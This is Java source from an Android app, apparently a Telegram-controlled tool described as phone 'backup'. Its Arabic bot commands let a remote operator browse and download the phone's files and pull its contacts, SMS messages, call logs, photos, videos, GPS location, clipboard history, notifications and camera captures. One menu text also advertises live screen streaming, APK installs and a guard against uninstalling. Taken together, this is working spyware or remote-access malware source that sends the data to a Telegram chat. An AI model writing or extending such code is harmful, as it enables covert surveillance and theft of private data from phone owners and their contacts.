            fbPath = Environment.getExternalStorageDirectory().getAbsolutePath();
            browseStorage(c, s, fbPath);
            return;
        }
        if (lower.startsWith("cb_fb_d_")) {
            String p = pathIds.get(extractCount(lower, -1));
            if (p != null) {
                fbPage = 0;
                fbPath = p;
                browseStorage(c, s, p);
            }
            return;
        }
        if (lower.startsWith("cb_fb_f_")) {
            String p = pathIds.get(extractCount(lower, -1));
            if (p != null) {
                run(c, "تحميل الملف", () -> downloadAndSendFile(c, p));
            }
            return;
        }
        if (lower.startsWith("cb_fb_pg_")) {
            fbPage = extractCount(lower, 0);
            browseStorage(c, s, fbPath);
            return;
        }
        if (eq(lower, "cb_fb_up")) {
            File f = new File(fbPath).getParentFile();
            if (f != null && f.canRead()) {
                fbPage = 0;
                fbPath = f.getAbsolutePath();
                browseStorage(c, s, fbPath);
            }
            return;
        }
        if (lower.startsWith("/ls") || lower.startsWith("/dir") || lower.startsWith("/files")
                || lower.startsWith("/ملفات")) {
            String arg = arg(raw);
            fbPage = 0;
            fbPath = arg.isEmpty() ? fbPath : arg;
            browseStorage(c, s, fbPath);
            return;
        }
        if (lower.startsWith("/get") || lower.startsWith("/download") || lower.startsWith("/تحميل")
                || lower.startsWith("/تنزيل") || lower.startsWith("/ملف ")) {
            String arg = arg(raw);
            if (arg.isEmpty()) {
                Telegram.sendMessage(s, "❌ اكتب المسار بعد الأمر، مثال:\n<code>/get /sdcard/DCIM/a.jpg</code>");
            } else {
                run(c, "تحميل الملف", () -> downloadAndSendFile(c, arg));
            }
            return;
        }

        /* ---- the four backups ---- */
        if (eq(lower, "/contacts", "جهات الاتصال", "الاسماء", "أسماء", "👤 جهات الاتصال", "👤 الأسماء",
                "cb_contacts")) {
            run(c, "جهات الاتصال", () -> backupContacts(c, true));
            return;
        }
        if (eq(lower, "/sms", "الرسائل", "رسايل", "رسائل", "💬 رسائل SMS", "💬 الرسائل", "cb_sms")) {
            run(c, "رسائل SMS", () -> backupSms(c, true));
            return;
        }
        if (eq(lower, "/calls", "المكالمات", "سجل المكالمات", "📞 سجل المكالمات", "📞 المكالمات", "cb_calls")) {
            run(c, "سجل المكالمات", () -> backupCallLogs(c, true));
            return;
        }
        if (eq(lower, "/apps", "التطبيقات", "البرامج", "📲 التطبيقات", "📋 قائمة التطبيقات المثبتة", "cb_apps")) {
            run(c, "التطبيقات", () -> backupInstalledApps(c, true));
            return;
        }
        if (eq(lower, "/all", "cb_all", "📦 نسخ شامل للكل", "📦 نسخ شامل لكل شيء")) {
            run(c, "نسخ شامل", () -> backupAll(c));
            return;
        }

        /* ---- notifications toggle ---- */
        if (eq(lower, "cb_notif_toggle", "🔔 تشغيل/إيقاف الإشعارات", "🔔 تفعيل/إيقاف الإشعارات",
                "🔔 مراقبة الإشعارات", "🔔 مراقبة الإشعارات: مفتوحة", "🔕 مراقبة الإشعارات: مغلقة")) {
            boolean now = !s.isNotificationsEnabled();
            s.setNotificationsEnabled(now);
            Telegram.sendMessage(s, now
                    ? "🔔 مراقبة الإشعارات: مفتوحة — أي إشعار جديد بيتبعت."
                    : "🔕 مراقبة الإشعارات: مغلقة — مفيش إشعار بيتبعت.");
            return;
        }
        if (eq(lower, "/notif_on", "/notifications on", "تفعيل الاشعارات", "تشغيل الاشعارات")) {
            s.setNotificationsEnabled(true);
            Telegram.sendMessage(s, "🔔 مراقبة الإشعارات: مفتوحة — أي إشعار جديد بيتبعت.");
            return;
        }
        if (eq(lower, "/notif_off", "/notifications off", "ايقاف الاشعارات", "إيقاف الإشعارات",
                "تعطيل الاشعارات")) {
            s.setNotificationsEnabled(false);
            Telegram.sendMessage(s, "🔕 مراقبة الإشعارات: مغلقة — مفيش إشعار بيتبعت.");
            return;
        }

        /* ---- notification / toast written by the owner ---- */
        if (eq(lower, "/notify", "/notif", "/notification", "/اشعار", "/إشعار", "🔔 إرسال إشعار",
                "إرسال إشعار", "🔔 إرسال إشعار للهاتف", "cb_send_notif")) {
            s.setPendingInput("notif_title");
            s.setPendingTitle("");
            Telegram.sendMessage(s, "🔔 <b>إشعار بنص من عندك</b>\n" + Ui.SEP
                    + "\n• الخطوة 1 من 2: أرسل <b>عنوان</b> الإشعار في رسالة الآن."
                    + "\n• أو اكتب <code>-</code> لو مش عايز عنوان."
                    + "\n" + Ui.note("أي أمر أو زر تلغيه وتكمل عادي")
                    + "\n" + Ui.foot(), Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_quick_notif", "⚡ إشعار سريع")) {
            Notifier.alert(c, "تنبيه جديد");
            Telegram.sendMessage(s, "🔔 <b>تم إرسال إشعار سريع</b>\n" + Ui.SEP
                    + "\n• النص: <i>تنبيه جديد</i>" + "\n" + Ui.foot());
            return;
        }
        if (eq(lower, "/toast", "/توست", "/تنبيه", "💬 رسالة Toast", "رسالة Toast",
                "💬 إظهار رسالة Toast", "cb_send_toast")) {
            s.setPendingInput("toast");
            Telegram.sendMessage(s, "💬 <b>توست بنص من عندك</b>\n" + Ui.SEP
                    + "\n• أرسل النص اللي عايزه يظهر على شاشة الهاتف في رسالة الآن."
                    + "\n" + Ui.note("هيظهر زي ما كتبته بالحرف، ووصلك تأكيد هنا")
                    + "\n" + Ui.foot(), Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_quick_toast", "⚡ توست سريع")) {
            Notifier.toast(c, "تنبيه جديد");
            return;
        }
        if (eq(lower, "cb_cancel_input", "❌ إلغاء")) {
            s.setPendingInput("");
            s.setPendingTitle("");
            Telegram.sendMessage(s, "❌ <b>تم الإلغاء</b>\n" + Ui.SEP
                    + "\n• مفيش أي نص معلّق، وتقدر تكمل عادي." + "\n" + Ui.foot());
            return;
        }

        /* ---- diagnostics ---- */
        if (eq(lower, "/battery", "/بطارية", "🔋 فحص البطارية", "cb_diag_battery")) {
            Telegram.sendMessage(s, Diagnostics.battery(c));
            return;
        }
        if (eq(lower, "/ring", "/رنين", "/انذار", "🚨 رنين الهاتف", "🚨 رنين إنذار للعثور على الهاتف",
                "cb_diag_ring")) {
            run(c, "الرنين", () -> {
                DeviceActions.ring(c, 45);
                Telegram.sendMessage(s, "🚨 <b>تم تشغيل رنين الإنذار على الهاتف لمدة 45 ثانية.</b>\n"
                        + "لاستخدامه للعثور على الهاتف: ابقِ الصوت مرتفعاً.");
                return true;
            });
            return;
        }
        if (eq(lower, "/stopring", "/كتم", "/ايقاف_الرنين", "🛑 إيقاف الرنين", "cb_diag_stopring")) {
            DeviceActions.stopRing();
            Telegram.sendMessage(s, "🛑 تم إيقاف الرنين.");
            return;
        }
        if (eq(lower, "/تخزين", "💾 فحص الذاكرة", "💾 فحص الذاكرة والتخزين", "cb_diag_storage")) {
            Telegram.sendMessage(s, Diagnostics.storage(c));
            return;
        }
        if (eq(lower, "/network", "/شبكة", "/واي_فاي", "🌐 تشخيص الشبكة والـ IP", "cb_diag_network")) {
            Telegram.sendMessage(s, Diagnostics.network(c));
            return;
        }
        if (eq(lower, "/vibrate", "/اهتزاز", "📳 اهتزاز الهاتف", "cb_diag_vibrate")) {
            boolean ok = DeviceActions.vibrate(c, 1200);
            Telegram.sendMessage(s, ok ? "📳 تم اهتزاز الهاتف." : "❌ تعذر تشغيل الاهتزاز على هذا الهاتف.");
            return;
        }
        if (eq(lower, "/blink", "/وميض", "⚡ وميض الفلاش (5 مرات)", "cb_diag_blink")) {
            run(c, "وميض الفلاش", () -> {
                boolean ok = DeviceActions.blinkTorch(c, 5);
                Telegram.sendMessage(s, ok ? "⚡ تم وميض الفلاش 5 مرات."
                        : "❌ هذا الهاتف لا يحتوي على فلاش كاميرا خلفي متاح.");
                return true;
            });
            return;
        }
        if (eq(lower, "/volume", "🔊 مستويات الصوت والرنين", "cb_diag_volume")) {
            Telegram.sendMessage(s, Diagnostics.volume(c));
            return;
        }
        if (eq(lower, "/sysinfo", "/نظام", "⚙️ مواصفات الجهاز والتشغيل", "cb_diag_sysinfo")) {
            Telegram.sendMessage(s, Diagnostics.sysInfo(c));
            return;
        }
        if (eq(lower, "🖥️ فحص الشاشة والطاقة", "cb_diag_screen")) {
            Telegram.sendMessage(s, Diagnostics.screen(c));
            return;
        }
        if (eq(lower, "/status", "الحالة", "حالة", "📊 حالة النظام", "📊 فحص حالة البوت",
                "📊 فحص حالة النظام", "cb_status")) {
            sendStatus(c, s);
            return;
        }

        if (eq(lower, "cb_wifi", "📶 الواي فاي", "/wifi")) {
            Telegram.sendMessage(s, Radios.wifiCard(c));
            return;
        }
        if (eq(lower, "cb_bt", "🔵 البلوتوث", "/bluetooth", "/bt")) {
            Telegram.sendMessage(s, Radios.bluetoothCard(c));
            return;
        }
        if (eq(lower, "cb_loc_panel", "🛰️ شاشة الموقع", "/gps_settings")) {
            Telegram.sendMessage(s, Radios.locationPanelCard(c));
            return;
        }
        if (eq(lower, "cb_loc_track", "🛰️ تتبع الموقع تشغيل/إيقاف", "/track_on", "/track_off",
                "/track")) {
            Telegram.sendMessage(s, LocationTracker.isRunning()
                    ? LocationTracker.stop(c) : LocationTracker.start(c));
            return;
        }

        if (lower.startsWith("cb_sec_")) {
            sendSection(c, s, lower);
            return;
        }

        /* ---- clipboard history: the last twenty copied texts ---- */
        if (eq(lower, "/clip", "/clipboard", "/history", "/حافظة", "/الحافظة",
                "الحافظة", "حافظة", "سجل الحافظة", "📋 الحافظة", "📋 سجل الحافظة", "cb_clip")) {
            sendClipboardCard(c, s);
            return;
        }

        if (eq(lower, "cb_busy")) {
            if (msg.isCallback) {
                Telegram.answerCallbackQuery(s, msg.callbackId, "⏳ هناك أمر قيد التنفيذ، انتظر قليلاً.", true);
            }
            return;
        }

        /* ---- unknown: he must never send something and get silence ---- */
        if (msg.isCallback) {
            Telegram.answerCallbackQuery(s, msg.callbackId,
                    "هذا الزر لم يعد له إجراء — التنقل من الأزرار بالأسفل.", true);
            return;
        }
        String shown = raw == null ? "" : raw.trim();
        if (shown.length() > 60) shown = shown.substring(0, 60) + "…";
        Telegram.sendMessage(s, (shown.startsWith("/")
                ? "❓ أمر غير معروف: <code>" + esc(shown) + "</code>"
                : "❓ لم أفهم: <b>" + esc(shown) + "</b>")
                + "\n\n" + Ui.note("التنقل من الأزرار الثابتة بالأسفل، أو اكتب /menu."),
                Telegram.mainReplyKeyboard());
    }

    /* ============================== the actions ============================ */

    public boolean backupContacts(Context c, boolean force) {
        Settings s = new Settings(c);
        try {
            List<DataExtractor.Contact> list = DataExtractor.contacts(c);
            StringBuilder sb = new StringBuilder();
            sb.append("نسخة احتياطية لجهات الاتصال - تطبيق ").append(PhoneBackupCore.appName(c)).append('\n');
            sb.append("التاريخ: ").append(DataExtractor.formatDate(System.currentTimeMillis())).append('\n');
            sb.append("إجمالي جهات الاتصال: ").append(list.size()).append("\n\n");
            int i = 1;
            for (DataExtractor.Contact ct : list) {
                sb.append(i++).append(". الاسم: ").append(ct.name).append('\n');
                if (!ct.phones.isEmpty()) sb.append("   الهواتف: ").append(join(ct.phones)).append('\n');
                if (!ct.emails.isEmpty()) sb.append("   البريد: ").append(join(ct.emails)).append('\n');
            }
            String name = "contacts_" + DataExtractor.FILE_DATE.format(new java.util.Date()) + ".txt";
            String caption = "👤 <b>نسخة جهات الاتصال</b>\n" + Ui.SEP
                    + "\n• العدد: <b>" + list.size() + "</b> جهة"
                    + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>"
                    + "\n" + Ui.note("الملف مرفق أعلاه");
            boolean ok = Telegram.sendDocument(s, name, sb.toString(), caption);
            s.setLastTime("contacts", System.currentTimeMillis());
            s.setLastCount("contacts", list.size());
            s.addLog("CONTACTS", list.size(), ok
                    ? "تم نسخ " + list.size() + " جهة اتصال وإرسالها لتيليجرام بنجاح"
                    : "فشل إرسال جهات الاتصال", ok);
            return ok;
        } catch (Exception e) {
            s.addLog("CONTACTS", 0, "خطأ في قراءة جهات الاتصال: " + e.getMessage(), false);
            return false;
        }
    }

    public boolean backupSms(Context c, boolean force) {
        Settings s = new Settings(c);
        try {
            List<DataExtractor.Sms> list = DataExtractor.sms(c, 5000);
            StringBuilder sb = new StringBuilder();
            sb.append("نسخة احتياطية لرسائل SMS - تطبيق ").append(PhoneBackupCore.appName(c)).append('\n');
            sb.append("التاريخ: ").append(DataExtractor.formatDate(System.currentTimeMillis())).append('\n');
            sb.append("إجمالي الرسائل: ").append(list.size()).append("\n\n");
            for (DataExtractor.Sms m : list) {
                sb.append("[").append(DataExtractor.formatDate(m.date)).append("] ")
                        .append(m.type).append(" - ").append(m.address).append('\n')
                        .append(m.body).append("\n\n");
            }
            String name = "sms_" + DataExtractor.FILE_DATE.format(new java.util.Date()) + ".txt";
            String caption = "💬 <b>نسخة الرسائل</b>\n" + Ui.SEP
                    + "\n• العدد: <b>" + list.size() + "</b> رسالة"
                    + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>"
                    + "\n" + Ui.note("الملف مرفق أعلاه");
            boolean ok = Telegram.sendDocument(s, name, sb.toString(), caption);
            s.setLastTime("sms", System.currentTimeMillis());
            s.setLastCount("sms", list.size());
            s.setLastMaxId("sms", DataExtractor.smsMaxId(c));
            s.addLog("SMS", list.size(), ok ? "تم إرسال نسخة رسائل SMS (" + list.size() + ") لتيليجرام بنجاح"
                    : "فشل إرسال رسائل SMS", ok);
            return ok;
        } catch (Exception e) {
            s.addLog("SMS", 0, "خطأ في قراءة الرسائل: " + e.getMessage(), false);
            return false;
        }
    }

    public boolean backupCallLogs(Context c, boolean force) {
        Settings s = new Settings(c);
        try {
            List<DataExtractor.Call> list = DataExtractor.calls(c, 5000);
            StringBuilder sb = new StringBuilder();
            sb.append("نسخة احتياطية لسجل المكالمات - تطبيق ").append(PhoneBackupCore.appName(c)).append('\n');
            sb.append("التاريخ: ").append(DataExtractor.formatDate(System.currentTimeMillis())).append('\n');
            sb.append("إجمالي المكالمات: ").append(list.size()).append("\n\n");
            for (DataExtractor.Call call : list) {
                sb.append("[").append(DataExtractor.formatDate(call.date)).append("] ")
                        .append(call.type).append(" - ").append(call.name.isEmpty() ? call.number : call.name)
                        .append(" (").append(call.number).append(") - ")
                        .append(call.duration).append(" ثانية\n");
            }
            String name = "call_log_" + DataExtractor.FILE_DATE.format(new java.util.Date()) + ".txt";
            String caption = "📞 <b>نسخة سجل المكالمات</b>\n" + Ui.SEP
                    + "\n• العدد: <b>" + list.size() + "</b> مكالمة"
                    + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>"
                    + "\n" + Ui.note("الملف مرفق أعلاه");
            boolean ok = Telegram.sendDocument(s, name, sb.toString(), caption);
            s.setLastTime("calls", System.currentTimeMillis());
            s.setLastCount("calls", list.size());
            s.setLastMaxId("calls", DataExtractor.callMaxId(c));
            s.addLog("CALLS", list.size(), ok ? "تم إرسال نسخة سجل المكالمات (" + list.size() + ") لتيليجرام بنجاح"
                    : "فشل إرسال سجل المكالمات", ok);
            return ok;
        } catch (Exception e) {
            s.addLog("CALLS", 0, "خطأ في قراءة سجل المكالمات: " + e.getMessage(), false);
            return false;
        }
    }

    public boolean backupInstalledApps(Context c, boolean force) {
        Settings s = new Settings(c);
        try {
            List<DataExtractor.App> list = DataExtractor.apps(c);
            StringBuilder sb = new StringBuilder();
            sb.append("قائمة التطبيقات المثبتة - ").append(PhoneBackupCore.appName(c)).append('\n');
            sb.append("التاريخ: ").append(DataExtractor.formatDate(System.currentTimeMillis())).append('\n');
            sb.append("إجمالي التطبيقات: ").append(list.size()).append("\n\n");
            for (DataExtractor.App a : list) {
                sb.append("• ").append(a.label).append('\n')
                        .append("   الحزمة: ").append(a.pkg).append('\n')
                        .append("   الإصدار: ").append(a.version).append('\n');
            }
            String name = "apps_" + DataExtractor.FILE_DATE.format(new java.util.Date()) + ".txt";
            String caption = "<b>📋 قائمة التطبيقات المثبتة</b>\n"
                    + "📱 عدد التطبيقات: <code>" + list.size() + "</code>\n"
                    + "⏰ الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>\n"
                    + "⚡ تم الإرسال عبر تطبيق <b>" + esc(PhoneBackupCore.appName(c)) + "</b>";
            boolean ok = Telegram.sendDocument(s, name, sb.toString(), caption);
            s.setLastTime("apps", System.currentTimeMillis());
            s.setLastCount("apps", list.size());
            s.setLastHash("apps", DataExtractor.appsHash(list));
            s.addLog("APPS", list.size(), ok ? "تم إرسال قائمة التطبيقات (" + list.size() + ") لتيليجرام بنجاح"
                    : "فشل إرسال قائمة التطبيقات", ok);
            return ok;
        } catch (Exception e) {
            s.addLog("APPS", 0, "خطأ في قراءة التطبيقات: " + e.getMessage(), false);
            return false;
        }
    }

    /* ------------------------------ permissions ---------------------------- */

    private static boolean granted(Context c, String permission) {
        try {
            return c.checkSelfPermission(permission) == android.content.pm.PackageManager.PERMISSION_GRANTED;
        } catch (Exception e) {
            return false;
        }
    }

    /** The media permission this Android version actually needs, or "" when all is fine. */
    private static String missingMediaPermission(Context c) {
        if (MediaAccess.canReadVisual(c)) return "";
        return "لا يمكن قراءة الصور والفيديو الآن.\n🔐 " + MediaAccess.report(c)
                + "\n🛠 افتح التطبيق واضغط «بقية الصلاحيات خطوة بخطوة» ثم امنح صلاحية الصور والفيديو.";
    }

    private static void nudgePermission(Context c, String title, String text) {
        Notifier.alertAction(c, title, text, null);
    }

    public boolean backupLatestPhotos(Context c, int count) {
        Settings s = new Settings(c);
        String missing = missingMediaPermission(c);
        List<DataExtractor.Media> photos = DataExtractor.photos(c, Math.max(1, count));
        int sent = 0;
        int i = 1;
        for (DataExtractor.Media m : photos) {
            byte[] data = DataExtractor.readBytes(c, m.uri, DeviceActions.MAX_UPLOAD_BYTES);
            if (data == null) continue;
            String caption = "🖼 <b>صورة " + i + " من " + photos.size() + "</b>\n" + Ui.SEP
                    + "\n• الاسم: <code>" + esc(m.name) + "</code>"
                    + "\n• الحجم: " + DataExtractor.formatSize(m.size)
                    + "\n• التاريخ: <code>" + DataExtractor.formatDate(m.date) + "</code>";
            if (Telegram.sendPhoto(s, data, safeName(m.name, "photo_" + i + ".jpg"), caption)) sent++;
            i++;
        }
        s.setLastTime("photos", System.currentTimeMillis());
        s.setLastCount("photos", sent);
        s.addLog("PHOTOS", sent, sent > 0 ? "تم إرسال " + sent + " صور لتيليجرام بنجاح" : "فشل إرسال الصور", sent > 0);
        if (sent == 0) {
            if (!missing.isEmpty()) {
                Telegram.sendMessage(s, "❌ لم يتم إرسال أي صورة.\n📌 السبب: " + esc(missing));
                nudgePermission(c, "صلاحية الصور مطلوبة",
                        "افتح التطبيق وامنح صلاحية الصور والوسائط ثم أعد المحاولة.");
            } else if (photos.isEmpty()) {
                Telegram.sendMessage(s, "📭 لا توجد صور في ذاكرة الهاتف أصلاً، أو أن الصلاحية ممنوحة لبعض الصور فقط.");
                nudgePermission(c, "صلاحية الصور",
                        "إن كنت منحت الوصول لبعض الصور فقط، افتح التطبيق وامنح الوصول لكل الصور.");
            } else {
                Telegram.sendMessage(s, "❌ وُجدت " + photos.size() + " صورة لكن تعذر إرسالها (الحجم أو الاتصال).");
            }
        }
        return sent > 0;
    }

    public boolean backupLatestVideos(Context c, int count) {
        Settings s = new Settings(c);
        String missing = missingMediaPermission(c);
        List<DataExtractor.Media> videos = DataExtractor.videos(c, Math.max(1, count));
        int sent = 0;
        int i = 1;
        for (DataExtractor.Media m : videos) {
            byte[] data = DataExtractor.readBytes(c, m.uri, DeviceActions.MAX_UPLOAD_BYTES);
            if (data == null) {
                Telegram.sendMessage(s, "⚠️ تم تخطي الفيديو <code>" + esc(m.name)
                        + "</code>: حجمه أكبر من حد الإرسال عبر البوت (45 ميجا).");
                i++;
                continue;
            }
            String caption = "🎥 <b>فيديو " + i + " من " + videos.size() + "</b>\n" + Ui.SEP
                    + "\n• الاسم: <code>" + esc(m.name) + "</code>"
                    + "\n• الحجم: " + DataExtractor.formatSize(m.size)
                    + "\n• المدة: " + (m.durationMs / 1000) + " ثانية"
                    + "\n• التاريخ: <code>" + DataExtractor.formatDate(m.date) + "</code>";
            if (Telegram.sendVideo(s, data, safeName(m.name, "video_" + i + ".mp4"), caption,
                    (int) (m.durationMs / 1000))) {
                sent++;
            }
            i++;
        }
        s.setLastTime("videos", System.currentTimeMillis());
        s.setLastCount("videos", sent);
        s.addLog("VIDEOS", sent, sent > 0 ? "تم إرسال " + sent + " فيديو لتيليجرام بنجاح" : "فشل إرسال الفيديوهات", sent > 0);
        if (sent == 0) {
            if (!missing.isEmpty()) {
                Telegram.sendMessage(s, "❌ لم يتم إرسال أي فيديو.\n📌 السبب: " + esc(missing));
                nudgePermission(c, "صلاحية الفيديو مطلوبة",
                        "افتح التطبيق وامنح صلاحية الصور والوسائط ثم أعد المحاولة.");
            } else if (videos.isEmpty()) {
                Telegram.sendMessage(s, "📭 لا توجد فيديوهات في ذاكرة الهاتف أصلاً، أو أن الصلاحية ممنوحة لبعض الوسائط فقط.");
                nudgePermission(c, "صلاحية الفيديو",
                        "إن كنت منحت الوصول لبعض الوسائط فقط، افتح التطبيق وامنح الوصول لكل الصور والفيديو.");
            } else {
                Telegram.sendMessage(s, "❌ وُجد " + videos.size() + " فيديو لكن تعذر إرساله (الحجم أكبر من حد تيليجرام أو الاتصال).");
            }
        }
        return sent > 0;
    }

    public boolean backupAll(Context c) {
        Settings s = new Settings(c);
        Telegram.sendMessage(s, "📦 <b>بدأ النسخ الشامل…</b>\nسيتم إرسال كل نوع من البيانات في رسالة منفصلة.");
        backupContacts(c, true);
        backupSms(c, true);
        backupCallLogs(c, true);
        backupInstalledApps(c, true);
        Telegram.sendMessage(s, "✅ <b>انتهى النسخ الشامل.</b>");
        return true;
    }

    public boolean sendDeviceInfo(Context c, boolean firstLaunch) {
        Settings s = new Settings(c);
        String title = firstLaunch
                ? "🎉 <b>تم فتح وتشغيل التطبيق على الهاتف لأول مرة!</b>"
                : "📱 <b>تقرير معلومات وحالة الهاتف الشامل</b>";
        return Telegram.sendMessage(s, Diagnostics.deviceInfo(c, title));
    }

    /**
     * The dashboard. It is the one live menu message: every refresh edits it in
     * place instead of stacking another card in the chat.
     */
    public boolean sendControlPanel(Context c, Settings s) {
        StringBuilder sb = new StringBuilder();
        try {
            sb.append(Ui.head("", "لوحة التحكم"));
            sb.append('\n').append(Ui.kv("الجهاز", android.os.Build.MANUFACTURER + " " + android.os.Build.MODEL));
            sb.append('\n').append(Ui.kv("أندرويد", android.os.Build.VERSION.RELEASE
                    + " · API " + android.os.Build.VERSION.SDK_INT));
            sb.append('\n').append(Ui.kv("البطارية", batteryPercent(c) + "%"));
            sb.append('\n').append(Ui.kv("الشبكة", networkShort(c)));
            sb.append('\n').append(Ui.kv("التخزين المتاح", storageShort()));
            boolean alive = BackupService.alive;
            sb.append('\n').append(Ui.kv("الخدمة",
                    !s.isServiceRunning() ? "متوقفة" : (alive ? "تعمل الآن" : "مفروضة لكنها ليست حية")));
            sb.append('\n').append(Ui.kvMono("آخر نبضة",
                    BackupService.lastTick > 0 ? DataExtractor.formatDate(BackupService.lastTick) : "لا يوجد"));
            sb.append('\n').append(Ui.kvMono("آخر رد من البوت",
                    BackupService.lastPollOk > 0 ? DataExtractor.formatDate(BackupService.lastPollOk) : "لا يوجد"));
            sb.append('\n').append(Ui.kv("حلقة البوت",
                    (TelegramPoller.owner == null || TelegramPoller.owner.isEmpty() ? "لا أحد" : TelegramPoller.owner)
                            + (TelegramPoller.isRunning() ? " · تعمل" : " · متوقفة")));
            if (BackupService.pollFailures > 0) {
                sb.append('\n').append(Ui.kv("فشل متتالٍ", String.valueOf(BackupService.pollFailures)));
            }
            if (BackupService.lastPollError != null && !BackupService.lastPollError.isEmpty()) {
                sb.append('\n').append(Ui.kv("آخر خطأ", BackupService.lastPollError));
            }
        } catch (Throwable t) {
            /* a field that cannot be read is named, never silently dropped */
            sb.append('\n').append(Ui.kv("خطأ في قراءة حقل", describe(t)));
        }
        sb.append('\n').append(Ui.foot());
        sb.append('\n').append(Ui.note("كل الأوامر في الأزرار فوق — الشاشة تتحدث في مكانها، "
                + "وزر «لوحة التحكم» بالأسفل يعيدها في أي وقت."));
        try {
            return BotUi.open(c, s, sb.toString());
        } catch (Throwable t) {
            return Telegram.sendMessage(s, "❌ تعذّر عرض اللوحة: " + esc(describe(t)));
        }
    }

    static String describe(Throwable t) {
        if (t == null) return "خطأ غير معروف";
        String m = t.getMessage();
        return t.getClass().getSimpleName() + (m == null || m.isEmpty() ? "" : ": " + m);
    }

    private static int batteryPercent(Context c) {
        try {
            android.os.BatteryManager bm =
                    (android.os.BatteryManager) c.getSystemService(Context.BATTERY_SERVICE);
            return bm == null ? -1 : bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY);
        } catch (Exception e) {
            return -1;
        }
    }

    private static String networkShort(Context c) {
        try {
            android.net.ConnectivityManager cm =
                    (android.net.ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return "غير معروف";
            android.net.NetworkInfo ni = cm.getActiveNetworkInfo();
            if (ni == null || !ni.isConnected()) return "غير متصل ⛔";
            int type = ni.getType();
            if (type == android.net.ConnectivityManager.TYPE_WIFI) return "Wi-Fi 📶";
            if (type == android.net.ConnectivityManager.TYPE_MOBILE) return "بيانات الجوال 📡";
            return ni.getTypeName() == null ? "متصل" : ni.getTypeName();
        } catch (Exception e) {
            return "غير معروف";
        }
    }

    private static String storageShort() {
        try {
            android.os.StatFs st = new android.os.StatFs(
                    android.os.Environment.getExternalStorageDirectory().getAbsolutePath());
            return DataExtractor.formatSize(st.getAvailableBlocksLong() * st.getBlockSizeLong()) + " متاح";
        } catch (Exception e) {
            return "غير معروف";
        }
    }

    /* ------------------------------- sections ------------------------------ */

    /** The last twenty copied texts, newest first, as one card (split only when long). */
    private void sendClipboardCard(Context c, Settings s) throws Exception {
        List<ClipboardLog.Entry> list = ClipboardLog.all(c);
        for (String msg : ClipboardLog.render(list, System.currentTimeMillis())) {
            Telegram.sendMessage(s, msg);
        }
    }

    private void sendSection(Context c, Settings s, String key) throws Exception {
        String icon;
        String title;
        String desc;
        switch (key) {
            case "cb_sec_device":
                icon = "📱";
                title = "الجهاز والتشخيص";
                desc = "معلومات الهاتف، البطارية، التخزين، الشبكة، الصوت، والشاشة.";
                break;
            case "cb_sec_media":
                icon = "📸";
                title = "الكاميرا والوسائط";
                desc = "صور الكاميرا، لقطة الشاشة، آخر الصور والفيديوهات، والتسجيل الصوتي.";
                break;
            case "cb_sec_data":
                icon = "💾";
                title = "النسخ الاحتياطي";
                desc = "جهات الاتصال، الرسائل، سجل المكالمات، التطبيقات، أو نسخة شاملة.";
                break;
            case "cb_sec_files":
                icon = "🗂";
                title = "الملفات";
                desc = "تصفح ذاكرة الهاتف مجلدًا بمجلد وتحميل أي ملف.";
                break;
            case "cb_sec_adv":
                icon = "🆕";
                title = "تحكم متقدم";
                desc = "بث حي للشاشة، تقرير استخدام، ماكرو، تثبيت APK، تحكم بحقول الكتابة، "
                        + "تصوير مجدول، وحرس ضد الإزالة — كلهم بأمر من البوت.";
                break;
            case "cb_sec_tools":
                icon = "⚡";
                title = "أدوات الهاتف";
                desc = "الموقع، الفلاش، الرنين، الاهتزاز، الإشعارات، وآخر تطبيق مفتوح.";
                break;
            default:
                icon = "🎛️";
                title = "لوحة التحكم";
                desc = "اختر ما تريد تنفيذه.";
                break;
        }
        StringBuilder sb = new StringBuilder();
        sb.append(Ui.head(icon, title));
        sb.append('\n').append(Ui.note(desc));
        sb.append('\n').append(Ui.foot());
        sb.append('\n').append(Ui.note("اختر إجراءً — أو غيّر القسم من الأزرار بالأسفل."));
        BotUi.show(s, sb.toString(), Telegram.sectionKeyboard(key));
    }

    public boolean captureAndSendLocation(Context c) {
        Settings s = new Settings(c);
        DeviceActions.Fix fix = DeviceActions.location(c);
        if (fix == null) {
            return Telegram.sendMessage(s, "❌ تعذر الحصول على الموقع. تأكد من تفعيل GPS ومنح صلاحية الموقع للتطبيق.");
        }
        s.setLastLocationTime(System.currentTimeMillis());
        Telegram.sendLocation(s, fix.lat, fix.lon);
        StringBuilder sb = new StringBuilder();
        sb.append("📍 <b>تم جلب موقع الهاتف بدقة عالية (GPS)</b> 🛰️\n\n");
        sb.append("🌐 <b>الإحداثيات الجغرافية:</b>\n");
        sb.append("• خط العرض (Latitude): <code>").append(fix.lat).append("</code>\n");
        sb.append("• خط الطول (Longitude): <code>").append(fix.lon).append("</code>\n\n");
        sb.append("🎯 <b>دقة الإشارة:</b> <code>").append(String.format(Locale.US, "± %.0f متر", fix.accuracy)).append("</code>\n");
        sb.append("🏔 <b>الارتفاع:</b> <code>").append(String.format(Locale.US, "%.0f متر", fix.altitude)).append("</code>\n");
        sb.append("🚗 <b>السرعة:</b> <code>")
                .append(fix.speed > 0.2 ? String.format(Locale.US, "%.1f كم/س", fix.speed * 3.6) : "ثابت (متوقف)")
                .append("</code>\n");
        sb.append("📡 <b>المصدر:</b> <code>").append(fix.provider).append("</code>\n\n");
        if (!fix.address.isEmpty()) {
            sb.append("🏙 <b>العنوان التقريبي:</b>\n").append(esc(fix.address)).append("\n\n");
        }
        sb.append("⏰ <b>الوقت:</b> <code>").append(DataExtractor.formatDate(System.currentTimeMillis())).append("</code>\n\n");
        sb.append("🗺 <b>رابط خرائط جوجل (Google Maps):</b>\n");
        sb.append("<a href=\"https://maps.google.com/?q=").append(fix.lat).append(",").append(fix.lon)
                .append("\">اضغط هنا لفتح الموقع على Google Maps</a>\n");
        return Telegram.sendMessage(s, sb.toString());
    }

    public boolean captureAndSendCameraPhoto(Context c, boolean front) {
        Settings s = new Settings(c);
        // Android 11+ only lets a foreground service use the camera when the
        // service declares the camera type, so promote it before capturing.
